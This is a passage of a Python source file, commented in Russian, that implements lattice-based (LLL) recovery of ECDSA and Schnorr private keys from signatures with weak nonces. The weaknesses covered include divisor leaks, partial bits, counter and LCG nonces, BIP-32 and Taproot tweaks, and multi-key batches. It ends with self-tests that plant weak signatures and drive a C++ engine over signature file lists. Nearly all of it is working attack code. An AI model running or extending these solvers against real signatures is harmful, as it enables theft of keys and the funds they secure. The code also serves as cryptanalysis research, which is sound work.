    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[int]:
    """
    Двойной/мульти-C-делитель на соседних или сдвинутых условиях (гипотеза H16):
    каждый элемент (C_j, shift_j) означает C_j | (k_i + shift_j) (т.е. k_i ≡ -shift_j mod C_j).
    Объединяет все условия по КТО в единый модуль D и вызывает solve_direct_c_hnp.
    """
    congs = [(C_j, (-shift_j) % C_j) for C_j, shift_j in shifts_and_mods]
    D, r_crt = crt_merge_congruences(congs)
    return solve_direct_c_hnp(sigs, D, known_rem=r_crt, pubkey=pubkey)


def solve_constrained_d_c_hnp(
    sigs: Sequence[Signature],
    C: int,
    known_rem: int = 0,
    d_congruences: Optional[Sequence[Tuple[int, int]]] = None,
    d_bits: Optional[int] = None,
    pubkey: Optional[Tuple[int, int]] = None,
    verify_fn: Optional[Callable[[int], bool]] = None,
) -> Optional[int]:
    """
    Обобщённый C-HNP при частично известном/слабом приватном ключе d
    (объединяет гипотезы H29, H47, H64, H108 и их гибрид H64+H47):
      - d_congruences: список (M_j, r_j) таких, что d ≡ r_j (mod M_j)
        (например, остатки с твистов E_6+/Invalid-Curve и/или известные младшие биты LSB);
      - d_bits: известная верхняя граница |d| < 2^d_bits (например, d_bits=128 для H108).
    """
    m = len(sigs)
    if m < 2 or C <= 1 or math.gcd(C, N) != 1:
        return None
    M_known, d_base = crt_merge_congruences(d_congruences or [])
    if d_bits is not None and 1 <= d_bits < 256:
        d_lim = min(N, 1 << d_bits)
    else:
        d_lim = N
    q_d_bound = max(1, d_lim // M_known)
    W_qd = max(1, N // q_d_bound)

    invC = pow(C, -1, N)
    rem_mod = known_rem % C
    half_q = (N // C) // 2
    S = 2 * C

    M = [[0] * (m + 2) for _ in range(m + 2)]
    for i, (r, s, z) in enumerate(sigs):
        si = pow(s, -1, N)
        t_i = (r * si) % N
        u_i = (z * si) % N
        A_i = (t_i * M_known * invC) % N
        B_i = _centered((((u_i + t_i * d_base - rem_mod) * invC) % N) - half_q, N)
        M[i][i] = N * S
        M[m][i] = A_i * S
        M[m + 1][i] = B_i * S
    M[m][m] = W_qd
    M[m + 1][m + 1] = N

    red = lll_reduce(M)
    checker = verify_fn if verify_fn is not None else (lambda d_try: verify_private_key(d_try, sigs, pubkey=pubkey))
    for rw in red:
        if rw[m] % W_qd != 0:
            continue
        q_d = abs(rw[m] // W_qd)
        for sgn in (1, -1):
            d_cand = (d_base + sgn * q_d * M_known) % N
            if checker(d_cand):
                return d_cand
    return None


def solve_msb_lsb_c_hnp(
    sigs_with_bits: Sequence[Tuple[int, int, int, int, int]],
    C: int,
    msb_bits: int = 0,
    lsb_bits: int = 0,
    known_rem: int = 0,
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[int]:
    """
    Объединённый гибрид MSB + LSB + C-divisor (гипотезы H138 + H77):
    элемент списка — (r_i, s_i, z_i, hi_msb, lo_lsb), где k_i имеют известные
    msb_bits старших бит, lsb_bits младших бит и k_i ≡ known_rem (mod C).
    При lsb_bits > 0 объединяет (C, known_rem) и (2^lsb_bits, lo_lsb) по КТО!
    """
    m = len(sigs_with_bits)
    if m < 2 or C <= 1 or math.gcd(C, N) != 1:
        return None
    if msb_bits < 0 or lsb_bits < 0 or msb_bits + lsb_bits >= 256:
        return None

    shift_msb = 1 << (256 - msb_bits) if msb_bits > 0 else N
    lsb_mod = 1 << lsb_bits
    raw_sigs: List[Signature] = [(r, s, z) for r, s, z, _, _ in sigs_with_bits]
    M = [[0] * (m + 2) for _ in range(m + 2)]

    for i, (r, s, z, hi_msb, lo_lsb) in enumerate(sigs_with_bits):
        congs = [(C, known_rem % C)]
        if lsb_bits > 0:
            congs.append((lsb_mod, lo_lsb % lsb_mod))
        D_i, r_comb = crt_merge_congruences(congs)
        invD = pow(D_i, -1, N)

        hi_val = (hi_msb * shift_msb) if msb_bits > 0 else 0
        rem_comb = (r_comb - (hi_val % D_i)) % D_i
        # k_i - hi_val = q_i * D_i + rem_comb, где 0 <= q_i < shift_msb // D_i
        q_bound = max(1, shift_msb // D_i)
        half_q = q_bound // 2
        scale_i = max(1, N // max(1, half_q if half_q > 0 else 1))

        si = pow(s, -1, N)
        known_offset = hi_val + rem_comb
        z_adj = (z - s * known_offset) % N
        M[i][i] = N * scale_i
        M[m][i] = ((r * si * invD) % N) * scale_i
        M[m + 1][i] = _centered(((z_adj * si * invD) % N) - half_q, N) * scale_i
    M[m][m] = 1
    M[m + 1][m + 1] = N

    red = lll_reduce(M)
    for rw in red:
        cand = abs(rw[m]) % N
        for d_try in (cand, (N - cand) % N):
            if verify_private_key(d_try, raw_sigs, pubkey=pubkey):
                return d_try
    return None


def solve_shared_prefix_c_hnp(
    sigs: Sequence[Signature],
    C: int,
    lo_bits: int = 128,
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[int]:
    """
    Общий неизвестный старший префикс K_hi + C | lo_i (гипотеза H81):
      k_i = (K_hi << lo_bits) + q_i * C + r_const, |q_i| < 2^lo_bits // C.
    Сокращает K_hi и r_const в разностях; при lo_bits=128 достаточно 3 подписей (4x4 LLL).
    """
    if len(sigs) < 3 or C <= 1 or math.gcd(C, N) != 1 or not (8 <= lo_bits < 256):
        return None
    q_bound = max(1, (1 << lo_bits) // C)
    return solve_diff_c_hnp(sigs, C, pubkey=pubkey, delta_bound=q_bound)


def solve_quadratic_counter_c_hnp(
    sigs: Sequence[Signature],
    C: int,
    c1_bits: int = 128,
    c2_bits: int = 96,
    indices: Optional[Sequence[int]] = None,
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[Tuple[int, int, int, int]]:
    """
    Квадратичный счётчик нонсов (гипотеза H78):
      k_t = (k_0 + t * c_1 + t^2 * c_2) mod N, где C | k_0, |c_1| < 2^c1_bits, |c_2| < 2^c2_bits.
    Возвращает (d, k_0, c_1, c_2) или None.
    """
    m = len(sigs)
    if m < 4 or C <= 1 or math.gcd(C, N) != 1:
        return None
    idx_list = list(range(m)) if indices is None else list(indices)
    if len(idx_list) != m:
        raise ValueError("Длина indices должна совпадать с числом подписей")

    W_eq = N
    W_q = C
    W_c1 = max(1, N >> c1_bits)
    W_c2 = max(1, N >> c2_bits)
    dim = m + 5
    M = [[0] * dim for _ in range(dim)]
    for t_pos, idx_val in enumerate(idx_list):
        M[t_pos][t_pos] = N * W_eq
        M[m][t_pos] = (-C) * W_eq
        M[m + 1][t_pos] = (-idx_val) * W_eq
        M[m + 2][t_pos] = (-(idx_val * idx_val)) * W_eq
    M[m][m] = W_q
    M[m + 1][m + 1] = W_c1
    M[m + 2][m + 2] = W_c2
    for t_pos, (r, s, z) in enumerate(sigs):
        si = pow(s, -1, N)
        M[m + 3][t_pos] = ((r * si) % N) * W_eq
        M[m + 4][t_pos] = ((z * si) % N) * W_eq
    M[m + 3][m + 3] = 1
    M[m + 4][m + 4] = N

    red = lll_reduce(M)
    for rw in red:
        if any(rw[t_pos] != 0 for t_pos in range(m)):
            continue
        cand = abs(rw[m + 3]) % N
        for d_try in (cand, (N - cand) % N):
            if verify_private_key(d_try, sigs, pubkey=pubkey):
                k0_rec = ((sigs[0][2] + sigs[0][0] * d_try) * pow(sigs[0][1], -1, N)) % N
                # При idx_list == [0, 1, ...] c_1, c_2 читаются напрямую с точностью до знака rw[m+4]
                sgn = 1 if rw[m + 4] == N else (-1 if rw[m + 4] == -N else 1)
                c1_rec = (sgn * rw[m + 1] // W_c1) if rw[m + 1] % W_c1 == 0 else 0
                c2_rec = (sgn * rw[m + 2] // W_c2) if rw[m + 2] % W_c2 == 0 else 0
                if idx_list[0] == 0:
                    k0_base = k0_rec
                else:
                    k0_base = (k0_rec - idx_list[0] * c1_rec - (idx_list[0] ** 2) * c2_rec) % N
                return d_try, k0_base, c1_rec, c2_rec
    return None


def solve_linear_counter_c_hnp(
    sigs: Sequence[Signature],
    C: int,
    c_bits: int = 32,
    indices: Optional[Sequence[int]] = None,
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[Tuple[int, int, int]]:
    """
    Линейный счётчик с C-модульным стартом (гипотеза H59):
      k_i = k_0 + idx_i * c_const (mod N), где C | k_0 (k_0 = C * q_0, 0 <= q_0 < N/C)
      и шаг счётчика c_const неизвестен (|c_const| < 2^c_bits).
    Возвращает (d, k_0, c_const) или None.
    """
    m = len(sigs)
    if m < 3 or math.gcd(C, N) != 1:
        return None
    idx_list = list(range(m)) if indices is None else list(indices)
    if len(idx_list) != m:
        raise ValueError("Длина indices должна совпадать с числом подписей")

    W_q = C
    W_c = max(1, N >> c_bits)
    W_eq = N

    dim = m + 4
    M = [[0] * dim for _ in range(dim)]
    for t_pos, idx_val in enumerate(idx_list):
        M[t_pos][t_pos] = N * W_eq
        M[m][t_pos] = (-C) * W_eq
        M[m + 1][t_pos] = (-idx_val) * W_eq
    M[m][m] = W_q
    M[m + 1][m + 1] = W_c
    for t_pos, (r, s, z) in enumerate(sigs):
        si = pow(s, -1, N)
        M[m + 2][t_pos] = ((r * si) % N) * W_eq
        M[m + 3][t_pos] = ((z * si) % N) * W_eq
    M[m + 2][m + 2] = 1
    M[m + 3][m + 3] = N

    red = lll_reduce(M)
    for rw in red:
        if any(rw[t_pos] != 0 for t_pos in range(m)):
            continue
        cand = abs(rw[m + 2]) % N
        for d_try in (cand, (N - cand) % N):
            if verify_private_key(d_try, sigs, pubkey=pubkey):
                k0_rec = ((sigs[0][2] + sigs[0][0] * d_try) * pow(sigs[0][1], -1, N)) % N
                sgn = 1 if rw[m + 3] == N else (-1 if rw[m + 3] == -N else 1)
                c_rec = (sgn * rw[m + 1] // W_c) if rw[m + 1] % W_c == 0 else 0
                k0_base = k0_rec if idx_list[0] == 0 else (k0_rec - idx_list[0] * c_rec) % N
                return d_try, k0_base, c_rec
    return None


def solve_generic_order_c_hnp(
    eqs_tu: Sequence[Tuple[int, int]],
    C: int,
    order_n: Optional[int] = None,
    verify_fn: Optional[Callable[[int], bool]] = None,
    known_rem: Optional[int] = 0,
    curve_name: Optional[str] = None,
) -> Optional[int]:
    """
    Универсальный C-HNP LLL-решатель над произвольным простым порядком order_n
    (поддержка NIST P-256 H31/H112, StarkCurve H113, BLS12-381 Fr H114, Ed25519 L_ed H151).
    Принимает сравнения k_i ≡ t_i * d + u_i (mod order_n) при известном k_i ≡ known_rem (mod C)
    или неизвестном общем остатке (known_rem=None -> разностный режим).
    """
    if order_n is None:
        if curve_name is None or curve_name not in CURVE_PROFILES:
            raise ValueError("Укажите order_n или корректный curve_name из CURVE_PROFILES")
        order_n = CURVE_PROFILES[curve_name]["order"]
    if len(eqs_tu) < 2 or math.gcd(C, order_n) != 1:
        return None
    invC = pow(C, -1, order_n)
    A: List[int] = []
    B_vec: List[int] = []
    if known_rem is None:
        if len(eqs_tu) < 3:
            return None
        t0, u0 = eqs_tu[0]
        for ti, ui in eqs_tu[1:]:
            A.append(((ti - t0) * invC) % order_n)
            B_vec.append(((ui - u0) * invC) % order_n)
        scale_S = C
    else:
        center = order_n // (2 * C)
        for ti, ui in eqs_tu:
            A.append((ti * invC) % order_n)
            B_vec.append((((ui - known_rem) * invC) - center) % order_n)
        scale_S = max(1, 2 * C)

    dim = len(A)
    M = [[0] * (dim + 2) for _ in range(dim + 2)]
    for i in range(dim):
        M[i][i] = order_n * scale_S
        M[dim][i] = A[i] * scale_S
        M[dim + 1][i] = B_vec[i] * scale_S
    M[dim][dim] = 1
    M[dim + 1][dim + 1] = order_n

    red = lll_reduce(M)
    for rw in red:
        cand = abs(rw[dim]) % order_n
        for d_try in (cand, (order_n - cand) % order_n):
            if d_try == 0:
                continue
            if verify_fn is None or verify_fn(d_try):
                return d_try
    return None


def solve_shared_lcg_multi_key_c_hnp(
    sigs_with_owners: Sequence[Tuple[int, Signature]],
    a_lcg: int,
    C: int,
    jitter_bits: int = 50,
    pubkeys: Optional[Sequence[Optional[Tuple[int, int]]]] = None,
) -> Optional[List[int]]:
    """
    Batch-LLL общего LCG-PRNG сразу по нескольким ключам (гипотеза H137):
      k_0 = q_0 * C, k_t = (a_lcg * k_{t-1} + delta_t) mod N, |delta_t| < 2^jitter_bits.
    Вход: список (owner_idx, (r, s, z)) последовательно по t = 0..m-1.
    Восстанавливает все ключи [d_0, d_1, ..., d_{K-1}] одновременно в одной решётке.
    """
    m = len(sigs_with_owners)
    if m < 4 or C <= 1 or math.gcd(C, N) != 1:
        return None
    owners = [o for o, _ in sigs_with_owners]
    sigs = [sg for _, sg in sigs_with_owners]
    num_keys = max(owners) + 1
    if any(o < 0 for o in owners) or num_keys < 1:
        return None

    W_q = C
    W_del = max(1, 1 << max(1, 256 - jitter_bits))
    W_c = 1 << 256
    dim = m + num_keys + 1
    invC = pow(C, -1, N)

    us = [(z * pow(s, -1, N)) % N for _, s, z in sigs]
    vs = [(r * pow(s, -1, N)) % N for r, s, _ in sigs]

    M = [[0] * dim for _ in range(dim)]
    M[0][0] = N * W_q
    for t in range(1, m):
        M[t][t] = N * W_del

    M[m + owners[0]][0] = ((vs[0] * invC) % N) * W_q
    for t in range(1, m):
        c_cur = m + owners[t]
        c_prev = m + owners[t - 1]
        M[c_cur][t] = (M[c_cur][t] + vs[t] * W_del) % (N * W_del)
        M[c_prev][t] = (M[c_prev][t] - a_lcg * vs[t - 1] * W_del) % (N * W_del)
    for k_idx in range(num_keys):
        M[m + k_idx][m + k_idx] = 1

    const_row = dim - 1
    M[const_row][0] = ((us[0] * invC) % N) * W_q
    for t in range(1, m):
        M[const_row][t] = ((us[t] - a_lcg * us[t - 1]) % N) * W_del
    M[const_row][const_row] = W_c

    red = lll_reduce(M)
    for rw in red:
        if abs(rw[const_row]) != W_c:
            continue
        sgn = 1 if rw[const_row] > 0 else -1
        cands = [((sgn * rw[m + k_idx]) % N) for k_idx in range(num_keys)]
        if any(d_c == 0 for d_c in cands):
            continue
        ok = True
        for k_idx, d_c in enumerate(cands):
            pk = pubkeys[k_idx] if (pubkeys is not None and k_idx < len(pubkeys)) else None
            owned_sigs = [sg for o, sg in sigs_with_owners if o == k_idx]
            if owned_sigs and not verify_private_key(d_c, owned_sigs, pubkey=pk):
                ok = False
                break
        if ok:
            return cands
    return None


def solve_coupled_keys_c_hnp(
    pairs: Sequence[Tuple[Signature, Signature]],
    C: int,
    same_key: bool = False,
    pubkey_a: Optional[Tuple[int, int]] = None,
    pubkey_b: Optional[Tuple[int, int]] = None,
) -> Optional[Tuple[int, int]]:
    """
    Связанные пары ключей/цепей (гипотезы H104 и H109):
      k_{B,i} - k_{A,i} ≡ 0 (mod C).
    - При same_key=True (H104, Cross-Chain Replay для одного ключа d) возвращает (d, d) по 2 парам.
    - При same_key=False (H109, Cross-Key Coupled для разных ключей d_A, d_B) решает (m+3)x(m+3)
      решётку и одновременно восстанавливает (d_A, d_B).
    """
    m = len(pairs)
    if m < 2 or C <= 1 or math.gcd(C, N) != 1:
        return None
    if same_key:
        d_res = solve_diff_divisible_pairs_c_hnp(pairs, C, pubkey=pubkey_a)
        return (d_res, d_res) if d_res is not None else None

    invC = pow(C, -1, N)
    half_q = (N // C) // 2
    dim = m + 3
    M = [[0] * dim for _ in range(dim)]
    sigs_a = [pa for pa, _ in pairs]
    sigs_b = [pb for _, pb in pairs]
    for i, ((r1, s1, z1), (r2, s2, z2)) in enumerate(pairs):
        s1i, s2i = pow(s1, -1, N), pow(s2, -1, N)
        t1, u1 = (r1 * s1i) % N, (z1 * s1i) % N
        t2, u2 = (r2 * s2i) % N, (z2 * s2i) % N
        M[i][i] = N * C
        M[m][i] = ((-t1 * invC) % N) * C
        M[m + 1][i] = ((t2 * invC) % N) * C
        M[m + 2][i] = _centered((((u2 - u1) * invC) % N) - half_q, N) * C
    M[m][m] = 1
    M[m + 1][m + 1] = 1
    M[m + 2][m + 2] = N

    red = lll_reduce(M)
    for rw in red:
        if abs(rw[m + 2]) != N:
            continue
        sgn = 1 if rw[m + 2] == N else -1
        d_a = (sgn * rw[m]) % N
        d_b = (sgn * rw[m + 1]) % N
        if verify_private_key(d_a, sigs_a, pubkey=pubkey_a) and verify_private_key(d_b, sigs_b, pubkey=pubkey_b):
            return d_a, d_b
    return None


def resolve_module(spec: str) -> Tuple[str, int]:
    if spec in KNOWN_MODULES:
        return spec, int(KNOWN_MODULES[spec]["C"])
    val = int(spec, 16) if spec.lower().startswith("0x") else int(spec, 10)
    return f"custom({val.bit_length()}b)", val


def _gen_planted_sigs(d_true: int, C: int, m_sigs: int, r_common: int) -> List[Signature]:
    q_lim = N // C
    sigs: List[Signature] = []
    for _ in range(m_sigs):
        k = secrets.randbelow(q_lim) * C + r_common
        R_pt = ec_mul(k, G)
        assert R_pt is not None
        r = R_pt[0] % N
        z = secrets.randbelow(N)
        s = (pow(k, -1, N) * (z + r * d_true)) % N
        sigs.append((r, s, z))
    return sigs


def run_self_test() -> None:
    print("[self-test] Проверка ecdsa_c_diff_solver в режимах diff и direct...")
    diff_tests = [
        ("n+1_smooth", 7),   # 6 * 45.52 = 273.1 > 256
        ("6n+1_smooth", 6),  # 5 * 54.52 = 272.6 > 256
        ("5n-21_smooth", 3), # 2 * 145.85 = 291.7 > 256 (всего 3 подписи!)
    ]
    for mod_name, m_sigs in diff_tests:
        C = int(KNOWN_MODULES[mod_name]["C"])
        d_true = secrets.randbelow(N - 1) + 1
        pubkey = ec_mul(d_true, G)
        sigs = _gen_planted_sigs(d_true, C, m_sigs, secrets.randbelow(C))

        t0 = time.time()
        d_found = solve_diff_c_hnp(sigs, C, pubkey=pubkey)
        assert d_found == d_true, f"Failed diff for {mod_name}: {d_found} != {d_true}"
        d_found_nopub = solve_diff_c_hnp(sigs, C, pubkey=None)
        assert d_found_nopub == d_true, f"Failed diff no-pubkey verification for {mod_name}"
        print(
            f"  [PASS diff]   {mod_name:14s} (log2(C)={math.log2(C):6.2f}b, m={m_sigs:2d}, неизвестный r): "
            f"{time.time() - t0:.4f}s"
        )

    direct_tests = [
        ("n+1_smooth", 6),   # 6 * 46.52 = 279.1 > 256 (на 1 подпись меньше!)
        ("5n-21_smooth", 2), # 2 * 146.85 = 293.7 > 256 (всего 2 подписи!)
    ]
    for mod_name, m_sigs in direct_tests:
        C = int(KNOWN_MODULES[mod_name]["C"])
        d_true = secrets.randbelow(N - 1) + 1
        pubkey = ec_mul(d_true, G)
        sigs = _gen_planted_sigs(d_true, C, m_sigs, 0)

        t0 = time.time()
        d_found = solve_direct_c_hnp(sigs, C, known_rem=0, pubkey=pubkey)
        assert d_found == d_true, f"Failed direct for {mod_name}: {d_found} != {d_true}"
        print(
            f"  [PASS direct] {mod_name:14s} (log2(2C)={math.log2(2*C):5.2f}b, m={m_sigs:2d}, C|k_i): "
            f"{time.time() - t0:.4f}s"
        )

    # Малый делитель C=631 (m=36, 38x38 решётка) тестируем через C++/GMP-движок + проверку #-комментариев
    C_631 = int(KNOWN_MODULES["n-1_631"]["C"])
    d_631 = secrets.randbelow(N - 1) + 1
    sigs_631 = _gen_planted_sigs(d_631, C_631, 36, 0)
    with tempfile.TemporaryDirectory() as td:
        csv_p = Path(td) / "planted_631.txt"
        fl_p = Path(td) / "list.txt"
        rows = ["# planted C=631 test\n", "# Format: r,s,z\n"] + [
            f"{r:064x},{s:064x},{z:064x}\n" for r, s, z in sigs_631
        ]
        csv_p.write_text("".join(rows), encoding="utf-8")
        fl_p.write_text(str(csv_p) + "\n", encoding="utf-8")
        assert len(load_csv_signatures(csv_p)) == 36
        t0 = time.time()
        bin_path = ensure_cpp_engine()
        res = subprocess.run(
            [
                str(bin_path), "--filelist", str(fl_p), "--modules", "n-1_631",
                "--mode", "direct", "--known-rem", "0", "--windows", "1", "--threads", "1",
            ],
            capture_output=True, text=True, check=True,
        )
        assert hex(d_631) in res.stdout, f"Failed C++ direct for n-1_631: {res.stdout}"
        print(
            f"  [PASS direct] {'n-1_631 (C++)':14s} (log2(2C)={math.log2(2*C_631):5.2f}b, m=36, C|k_i): "
            f"{time.time() - t0:.4f}s"
        )

    # Негативный контроль: разные mod C -> None в обоих режимах
    C_n1 = int(KNOWN_MODULES["n+1_smooth"]["C"])
    d_true = secrets.randbelow(N - 1) + 1
    bad_sigs: List[Signature] = []
    for _ in range(7):
        k = secrets.randbelow(N - 1) + 1
        r = ec_mul(k, G)[0] % N
        z = secrets.randbelow(N)
        s = (pow(k, -1, N) * (z + r * d_true)) % N
        bad_sigs.append((r, s, z))
    assert solve_diff_c_hnp(bad_sigs, C_n1) is None
    assert solve_direct_c_hnp(bad_sigs[:6], C_n1, known_rem=0) is None
    print("  [PASS] Негативный контроль (независимые nonce mod C): diff & direct вернули None.")

    # Тест слепого детектора H149 (blind_detect_c_leak)
    C_n1p = int(KNOWN_MODULES["n-1_p5"]["C"])
    C_5n21 = int(KNOWN_MODULES["5n-21_smooth"]["C"])
    C_6n1 = int(KNOWN_MODULES["6n+1_smooth"]["C"])
    d_h149 = secrets.randbelow(N - 1) + 1
    leak_sigs = _gen_planted_sigs(d_h149, C_n1p, 7, 0)
    det_pos, bits_pos, d_det = blind_detect_c_leak(leak_sigs, C_n1p)
    det_neg, bits_neg, d_neg = blind_detect_c_leak(bad_sigs[:7], C_n1p)
    assert det_pos and d_det == d_h149 and bits_pos < 258.0
    assert (not det_neg) and d_neg is None and bits_neg > 260.0
    print(f"  [PASS H149] Слепой детектор: C|k={bits_pos:.2f}b (<258b, d найден) vs rand={bits_neg:.2f}b (>260b).")

    # Тест H80: мультигрупповой diff-LLL (разные неизвестные остатки)
    d_h80 = secrets.randbelow(N - 1) + 1
    rA = secrets.randbelow(C_n1p)
    rB = secrets.randbelow(C_6n1)
    gA = _gen_planted_sigs(d_h80, C_n1p, 4, rA)
    gB = _gen_planted_sigs(d_h80, C_6n1, 4, rB)
    assert solve_split_group_c_hnp([(gA, C_n1p), (gB, C_6n1)]) == d_h80
    print("  [PASS H80] Мультигрупповой diff-LLL (4 mod C_N1P + 4 mod C_6N1): d восстановлен.")

    # Тест H138: гибрид 32b MSB + C_N1P за 4 подписи
    d_h138 = secrets.randbelow(N - 1) + 1
    sigs_msb = []
    for _ in range(4):
        k = (secrets.randbelow(N // C_n1p - 1) + 1) * C_n1p
        r = ec_mul(k, G)[0] % N
        z = secrets.randbelow(N)
        s = (pow(k, -1, N) * (z + r * d_h138)) % N
        sigs_msb.append((r, s, z, k >> 224))
    assert solve_partial_msb_c_hnp(sigs_msb, C_n1p, msb_bits=32) == d_h138
    print("  [PASS H138] Гибрид 32b-MSB + C_N1P (4 подписи): d восстановлен.")

    # Тест H134 / H102: BIP-32 / Taproot tweaks (разные дочерние ключи -> мастер-ключ)
    d_master = secrets.randbelow(N - 1) + 1
    sigs_tw = []
    for idx in range(6):
        tw = secrets.randbelow(N - 1) + 1
        d_ch = (d_master + tw) % N
        r, s, z = _gen_planted_sigs(d_ch, C_n1p, 1, 0)[0]
        sigs_tw.append((r, s, z, tw))
    assert solve_bip32_tweaks_c_hnp(sigs_tw, C_n1p, known_rem=0, master_pubkey=ec_mul(d_master, G)) == d_master
    print("  [PASS H134] BIP-32 / Taproot tweaks: мастер-ключ восстановлен по 6 дочерним подписям.")

    # Тест H155: мультипликативная ротация ключей d_i = u_i * d_master
    d_rot = secrets.randbelow(N - 1) + 1
    sigs_rot = []
    for _ in range(6):
        u_i = secrets.randbelow(N - 1) + 1
        r, s, z = _gen_planted_sigs((u_i * d_rot) % N, C_n1p, 1, 0)[0]
        sigs_rot.append((r, s, z, u_i))
    assert solve_multiplicative_rotation_c_hnp(sigs_rot, C_n1p, known_rem=0, master_pubkey=ec_mul(d_rot, G)) == d_rot
    print("  [PASS H155] Мультипликативная ротация d_i = u_i*d_master: мастер-ключ восстановлен.")

    # Тест H136: линейный Schnorr / MuSig2
    d_sch = secrets.randbelow(N - 1) + 1
    sch_sigs, r_xs = [], []
    for _ in range(6):
        k = (secrets.randbelow(N // C_n1p - 1) + 1) * C_n1p
        e = secrets.randbelow(N - 1) + 1
        s = (k + e * d_sch) % N
        sch_sigs.append((e, s))
        r_xs.append(ec_mul(k, G)[0] % N)
    assert solve_linear_schnorr_c_hnp(sch_sigs, C_n1p, known_rem=0, r_points_x=r_xs) == d_sch
    print("  [PASS H136] Линейный Schnorr / MuSig2 (6 подписей без s^-1): d восстановлен.")

    # Тест H75: LCG с известным множителем + 100b джиттер за 3 подписи
    a_lcg = 6364136223846793005
    J_b = 1 << 100
    d_lcg = secrets.randbelow(N - 1) + 1
    k0 = (secrets.randbelow(N // C_n1p - 1) + 1) * C_n1p
    k1 = (a_lcg * k0 + secrets.randbelow(J_b - 1) + 1) % N
    k2 = (a_lcg * k1 + secrets.randbelow(J_b - 1) + 1) % N
    sigs_lcg = []
    for k in (k0, k1, k2):
        r = ec_mul(k, G)[0] % N
        z = secrets.randbelow(N)
        s = (pow(k, -1, N) * (z + r * d_lcg)) % N
        sigs_lcg.append((r, s, z))
    assert solve_lcg_drift_c_hnp(sigs_lcg, a_lcg, C_n1p, jitter_bits=100) == d_lcg
    print("  [PASS H75] LCG + 100b-джиттер (3 подписи): d восстановлен.")

    # Тест H110: Unknown-Hash ECDSA (64b z_i неизвестны + C_5N21 | k_i)
    d_unk = secrets.randbelow(N - 1) + 1
    rs_unk, z_unk = [], []
    for _ in range(4):
        k = (secrets.randbelow(N // C_5n21 - 1) + 1) * C_5n21
        r = ec_mul(k, G)[0] % N
        z = secrets.randbelow((1 << 64) - 1) + 1
        s = (pow(k, -1, N) * (z + r * d_unk)) % N
        rs_unk.append((r, s))
        z_unk.append(z)
    res_unk = solve_unknown_hash_c_hnp(rs_unk, C_5n21, z_bits=64)
    assert res_unk is not None and res_unk == (d_unk, z_unk)
    print("  [PASS H110] Unknown-Hash ECDSA (4 пары (r,s), скрытые 64b z_i): d и все 4 хеша восстановлены.")

    # C++ тест H103 (повтор 128b половины) + H141 (смешанный BIP-62 LOW_S ±q*C)
    bin_path = ensure_cpp_engine()
    d_cpp_ext = secrets.randbelow(N - 1) + 1
    C_eff_128 = (C_n1p * (1 + (1 << 128))) % N
    qb128 = (1 << 128) // C_n1p
    sigs_c103 = []
    for _ in range(2):
        k103 = ((secrets.randbelow(qb128 - 1) + 1) * C_eff_128) % N
        r103 = ec_mul(k103, G)[0] % N
        z103 = secrets.randbelow(N)
        s103 = (pow(k103, -1, N) * (z103 + r103 * d_cpp_ext)) % N
        sigs_c103.append((r103, s103, z103))
    sigs_clows = []
    for idx in range(4):
        k_ls = (secrets.randbelow(N // C_5n21 - 1) + 1) * C_5n21
        if idx % 2 == 1:
            k_ls = N - k_ls  # принудительно чередуем +q*C и -q*C (имитация mixed LOW_S)
        r_ls = ec_mul(k_ls, G)[0] % N
        z_ls = secrets.randbelow(N)
        s_ls = (pow(k_ls, -1, N) * (z_ls + r_ls * d_cpp_ext)) % N
        sigs_clows.append((r_ls, s_ls, z_ls))
    with tempfile.TemporaryDirectory() as td:
        p103 = Path(td) / "cpp_h103.csv"
        plows = Path(td) / "cpp_lows.csv"
        fl_ext = Path(td) / "list_ext.txt"
        p103.write_text("".join(f"{r:064x},{s:064x},{z:064x}\n" for r, s, z in sigs_c103), encoding="utf-8")
        plows.write_text("".join(f"{r:064x},{s:064x},{z:064x}\n" for r, s, z in sigs_clows), encoding="utf-8")
        fl_ext.write_text(f"{p103}\n{plows}\n", encoding="utf-8")
        r103 = subprocess.run(
            [str(bin_path), "--filelist", str(fl_ext), "--modules", "n-1_p5,5n-21_smooth", "--mode", "h103", "--windows", "1", "--threads", "2"],
            capture_output=True, text=True, check=True,
        )
        assert "mode=h103" in r103.stdout and hex(d_cpp_ext) in r103.stdout, r103.stdout
        rlows = subprocess.run(
            [str(bin_path), "--filelist", str(fl_ext), "--modules", "5n-21_smooth", "--mode", "lows", "--windows", "1", "--threads", "2"],
            capture_output=True, text=True, check=True,
        )
        assert "mode=lows" in rlows.stdout and hex(d_cpp_ext) in rlows.stdout, rlows.stdout
        # Негативный контроль + позитивный C++ тест для --mode blind (H149)
        p_blind_pos = Path(td) / "cpp_blind_pos.csv"
        p_blind_neg = Path(td) / "cpp_blind_neg.csv"
        fl_blind_pos = Path(td) / "list_bpos.txt"
        fl_blind_neg = Path(td) / "list_bneg.txt"
        sigs_bpos = _gen_planted_sigs(d_cpp_ext, C_n1p, 7, 0)
        p_blind_pos.write_text("".join(f"{r:064x},{s:064x},{z:064x}\n" for r, s, z in sigs_bpos), encoding="utf-8")
        p_blind_neg.write_text("".join(f"{r:064x},{s:064x},{z:064x}\n" for r, s, z in bad_sigs[:7]), encoding="utf-8")
        fl_blind_pos.write_text(f"{p_blind_pos}\n", encoding="utf-8")
        fl_blind_neg.write_text(f"{p_blind_neg}\n", encoding="utf-8")
        rbpos = subprocess.run(
            [str(bin_path), "--filelist", str(fl_blind_pos), "--modules", "n-1_p5", "--mode", "blind", "--windows", "1", "--threads", "1"],
            capture_output=True, text=True, check=True,
        )
        assert "mode=blind" in rbpos.stdout and hex(d_cpp_ext) in rbpos.stdout, rbpos.stdout
        rbneg = subprocess.run(
            [str(bin_path), "--filelist", str(fl_blind_neg), "--modules", "n-1_p5", "--mode", "blind", "--windows", "1", "--threads", "1"],
            capture_output=True, text=True, check=True,
        )
        assert "hits=0" in rbneg.stdout and "blind_anomalies=0" in rbneg.stdout, rbneg.stdout

        # Новые C++ режимы: H45 (diff_pairs), H135 (jitter), H108 (weak_d --d-bits 128)
        p_dp = Path(td) / "cpp_dp.csv"
        p_jit = Path(td) / "cpp_jit.csv"
        p_wd = Path(td) / "cpp_wd.csv"
        fl_dp = Path(td) / "fl_dp.txt"
        fl_jit = Path(td) / "fl_jit.txt"
        fl_wd = Path(td) / "fl_wd.txt"
        sigs_dp = []
        for _ in range(3):
            ka = secrets.randbelow(N - 1) + 1
